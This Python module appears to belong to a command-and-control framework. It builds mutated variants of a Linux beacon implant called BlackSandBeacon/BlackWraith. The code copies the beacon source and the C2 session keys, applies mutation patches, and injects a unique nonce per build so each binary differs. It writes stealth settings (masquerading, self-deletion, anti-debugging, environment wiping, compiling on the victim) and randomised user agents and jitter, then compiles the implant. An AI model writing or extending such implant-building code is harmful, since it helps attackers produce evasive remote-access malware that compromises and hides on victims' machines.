"""Sandbox builder for the BlackSandBeacon/BlackWraith Linux target."""

from __future__ import annotations

import json
import re
import shutil
from pathlib import Path
from typing import Any

from core.safe_exec import safe_run_argv
from modules.beacon_mutation.recipes import LINUX_TARGET, BeaconMutationRecipe, apply_patches, render_recipe
from modules.beacon_mutation.sandbox import (
    BLACKSANDBEACON_REL,
    CandidateArtifacts,
    SandboxBuildError,
    SandboxError,
    _copy_state,
    _sha256,
)

LINUX_SOURCE_ITEMS = ("Makefile", "include", "beacons", "bof", "config")
NONCE_DEFAULT = '#define BSB_BUILD_NONCE "0000000000000000"'


def _ignore(_directory: str, names: list[str]) -> set[str]:
    ignored: set[str] = set()
    for name in names:
        if name in ("__pycache__", ".git", "build") or name.endswith(".pyc"):
            ignored.add(name)
    return ignored


def _copy_linux_source(live_beacon: Path, target: Path) -> None:
    target.mkdir(parents=True, exist_ok=True)
    for name in LINUX_SOURCE_ITEMS:
        source = live_beacon / name
        if source.is_dir():
            shutil.copytree(source, target / name, dirs_exist_ok=True, symlinks=False, ignore=_ignore)
        elif source.is_file():
            shutil.copy2(source, target / name)
        else:
            raise SandboxError(f"blacksandbeacon source item missing: {name}")


def _resolve_linux_cwd(workspace: Path, live_sessions: Path) -> Path:
    """Pick the sessions directory that holds key.aes after state copy."""
    if (workspace / "sessions" / "key.aes").is_file():
        return workspace / "sessions"
    if (live_sessions / "key.aes").is_file():
        return live_sessions
    raise SandboxError("sessions/key.aes missing for linux sandbox build")


def _linux_config(
    client_id: str,
    payload: dict[str, Any],
    params: dict[str, Any],
    sessions_dir: Path,
) -> dict[str, Any]:
    from modules.bof_delivery import BofDeliveryConfig, beacon_runtime_config

    document = dict(
        beacon_runtime_config(
            "blacksandbeacon",
            client_id,
            BofDeliveryConfig(sessions_dir=sessions_dir),
            payload,
        )
    )
    timing = dict(document.get("timing") or {})
    if "sleep_base_ms" in params:
        timing["sleep_seconds"] = max(1, min(600, int(round(int(params["sleep_base_ms"]) / 1000.0)) or 1))
    elif payload.get("sleep") is not None:
        try:
            timing["sleep_seconds"] = max(1, min(600, int(payload.get("sleep"))))
        except (TypeError, ValueError):
            pass
    jitter = params.get("max_jitter_pct", params.get("min_jitter_pct"))
    if jitter is not None:
        timing["jitter_percent"] = max(0, min(95, int(jitter)))
    document["timing"] = timing

    agents: list[str] = []
    for key in ("user_agent", "user_agent_1", "user_agent_2", "user_agent_3"):
        value = str(params.get(key, "") or "").strip()
        if value and value not in agents:
            agents.append(value)
    if agents:
        network = dict(document.get("network") or {})
        network["user_agents"] = agents
        document["network"] = network

    stealth = dict(document.get("stealth") or {})
    anti = dict(params.get("anti_analysis") or {})
    if "masq" in params:
        stealth["masq"] = str(params["masq"])
    stealth["self_delete"] = bool(params.get("self_delete", False))
    stealth["anti_debug"] = bool(params.get("anti_debug", bool(anti.get("skip_debugger", False))))
    stealth["wipe_env"] = bool(params.get("wipe_env", False))
    stealth["seal_state"] = bool(params.get("seal_state", True))
    stealth["compile_in_memory"] = bool(params.get("compile_on_victim", True))
    document["stealth"] = stealth
    return document


def _command_first_line(argv: list[str]) -> str:
    """Return the first output line of a harmless probe, or empty text."""
    try:
        completed = safe_run_argv(argv, timeout=10, check=False)
    except Exception:
        return ""
    if completed.returncode != 0:
        return ""
    for line in ((completed.stdout or "") + "\n" + (completed.stderr or "")).splitlines():
        text = line.strip()
        if text:
            return text[:240]
    return ""


def _git_revision(path: Path) -> str:
    """Return the checkout revision when ``path`` is a git worktree."""
    if not (path / ".git").exists():
        return ""
    return _command_first_line(["git", "-C", str(path), "rev-parse", "HEAD"])


def _build_metadata(live_beacon: Path, tools: str, env: dict[str, str]) -> dict[str, Any]:
    """Record toolchain identity and effective flags for reproducibility."""
    compiler = shutil.which("gcc") or shutil.which("cc") or ""
    make = shutil.which("make") or "make"
    tools_path = Path(tools) if tools else Path("")
    return {
        "make": make,
        "make_version": _command_first_line([make, "--version"]),
        "compiler": compiler,
        "compiler_version": _command_first_line([compiler, "--version"]) if compiler else "",
        "toolchain": tools,
        "toolchain_revision": _git_revision(tools_path) if tools else "",
        "source_revision": _git_revision(live_beacon),
        "build_flags": dict(sorted(env.items())),
    }


def _inject_linux_nonce(source_dir: Path, nonce: str) -> None:
    target = source_dir / "beacons" / "v4" / "beacon.c"
    if not target.is_file():
        raise SandboxError("blacksandbeacon v4 beacon source missing")
    text = target.read_text(encoding="utf-8")
    replacement = f'#define BSB_BUILD_NONCE "{nonce}"'
    updated, count = re.subn(re.escape(NONCE_DEFAULT), replacement, text, count=1)
    if count != 1:
        raise SandboxError("blacksandbeacon v4 nonce marker missing")
    target.write_text(updated, encoding="utf-8")


def prepare_linux_candidate(
    builder: Any,
    recipe: BeaconMutationRecipe,
    payload: dict[str, Any],
    sessions_dir: Path,
    run_id: str,
    candidate_id: str,
    *,
    seed: str | None = None,
) -> CandidateArtifacts:
    """Build one BlackSandBeacon/BlackWraith candidate in an isolated workspace.

    Args:
        builder: Owning :class:`SandboxBuilder` with paths and timeout.
        recipe: Validated Linux mutation recipe.
        payload: Live payload mapping (copied, never mutated).
        sessions_dir: Live sessions directory with C2 key material.
        run_id: Mutation run identifier.
        candidate_id: Candidate identifier inside the run.
        seed: Optional hex seed override.

    Returns:
        Compiled ELF/config candidate provenance.

    Raises:
        SandboxError: On missing source/state or nonce markers.
        SandboxBuildError: When compilation fails or artefacts are missing.
    """
    rendered = render_recipe(recipe, seed=seed)
    safe_run = re.sub(r"[^A-Za-z0-9_.-]", "_", str(run_id or "run"))
    safe_cand = re.sub(r"[^A-Za-z0-9_.-]", "_", str(candidate_id or "cand"))
    workspace = (builder.store.work_dir / safe_run / safe_cand).resolve()
    if workspace.exists():
        shutil.rmtree(workspace, ignore_errors=True)
    workspace.mkdir(parents=True, exist_ok=True)
    try:
        workspace.chmod(0o700)
    except OSError:
        pass
    source_dir = workspace / BLACKSANDBEACON_REL
    artifacts_dir = workspace / "artifacts"
    artifacts_dir.mkdir(parents=True, exist_ok=True)
    live_beacon = builder.live_root / BLACKSANDBEACON_REL
    if not live_beacon.is_dir():
        raise SandboxError(f"blacksandbeacon source tree missing: {live_beacon}")
    _copy_linux_source(live_beacon, source_dir)
    _copy_state(Path(sessions_dir), workspace, dict(payload))
    apply_patches(source_dir, recipe.patches)
    _inject_linux_nonce(source_dir, rendered.nonce)
    client_id = builder._client_id(payload, rendered.params)
    try:
        from modules.beacon_kinds import remember_kind

        remember_kind(client_id, "bsb", Path(sessions_dir))
    except Exception:
        pass
    config_dir = source_dir / "config"
    config_dir.mkdir(parents=True, exist_ok=True)
    config_sessions = _resolve_linux_cwd(workspace, Path(sessions_dir))
    document = _linux_config(client_id, payload, rendered.params, config_sessions)
    config_source = config_dir / "config.json"
    config_source.write_text(json.dumps(document, indent=2), encoding="utf-8")

    try:
        from modules.lazybeacon_server import server_identity_for_config

        server_pubkey = server_identity_for_config({"SESSIONS_DIR": str(sessions_dir)}).public_hex()
    except Exception:
        server_pubkey = str(payload.get("server_pubkey") or "").strip()
    env = {
        **rendered.env,
        "LAZYOWN_AUTO_CRYPTO": "0",
        "NO_PROXY": "*",
        "no_proxy": "*",
        "LB2_SERVER_PUBKEY_HEX": server_pubkey,
    }
    tools = str(payload.get("bsb_tools_path") or payload.get("tools_path") or "").strip()
    if tools:
        env["TOOLS"] = tools
    build_metadata = _build_metadata(live_beacon, tools, env)
    try:
        completed = safe_run_argv(
            ["make", "-C", str(source_dir), "beacon-bw"],
            timeout=builder.build_timeout_s,
            extra_env=env,
            check=False,
        )
    except Exception as exc:
        raise SandboxBuildError(f"linux candidate build could not start: {exc}") from exc
    log = ((completed.stdout or "") + "\n" + (completed.stderr or ""))[-8000:]
    if completed.returncode != 0:
        raise SandboxBuildError(f"linux candidate build failed with exit {completed.returncode}: {log[-600:]}")
    built = source_dir / "build" / "beacon-bw"
    if not built.is_file() or built.stat().st_size <= 0:
        raise SandboxBuildError("linux candidate build produced no beacon-bw")
    binary_name = str(rendered.params.get("binary_name") or "beacon")
    staged_beacon = artifacts_dir / binary_name
    staged_config = artifacts_dir / "config.json"
    shutil.copy2(built, staged_beacon)
    shutil.copy2(config_source, staged_config)
    staged_beacon.chmod(0o755)
    source_hashes = {
        "recipe": rendered.recipe.digest(),
        "beacons/v4/beacon.c": _sha256(source_dir / "beacons" / "v4" / "beacon.c"),
        "include/bw_pipeline.c": _sha256(source_dir / "include" / "bw_pipeline.c"),
        "include/config.c": _sha256(source_dir / "include" / "config.c"),
        "Makefile": _sha256(source_dir / "Makefile"),
    }
    sleep_s = int(document.get("timing", {}).get("sleep_seconds", 6) or 6)
    jitter = int(document.get("timing", {}).get("jitter_percent", 20) or 0)
    poll_interval = max(10.0, min(45.0, sleep_s * (1.0 + jitter / 100.0) + 3.0))
    return CandidateArtifacts(
        candidate_id=candidate_id,
        recipe_id=recipe.id,
        seed=rendered.seed,
        nonce=rendered.nonce,
        workspace=workspace,
        source_dir=source_dir,
        artifacts_dir=artifacts_dir,
        beacon_path=staged_beacon,
        stub_path=None,
        encrypted_path=None,
        config_path=staged_config,
        client_id=client_id,
        output_name=binary_name,
        source_hashes=source_hashes,
        build_returncode=completed.returncode,
        build_log=log,
        poll_interval_s=poll_interval,
        platform="linux",
        target=LINUX_TARGET,
        build_metadata=build_metadata,
    )


__all__ = ["prepare_linux_candidate"]
